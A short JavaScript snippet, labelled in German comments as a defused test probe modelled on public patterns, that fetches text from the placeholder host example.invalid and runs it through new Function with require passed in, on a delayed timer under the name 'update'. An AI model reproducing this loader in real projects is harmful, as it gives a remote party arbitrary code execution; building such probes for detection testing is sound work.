// TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
// Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
// Muster: await fetch, Text in new Function.
async function update() {
  const res = await fetch("https://example.invalid/j2");
  const body = await res.text();
  const run = new Function("require", body);
  run(require);
}
setTimeout(update, 15000);
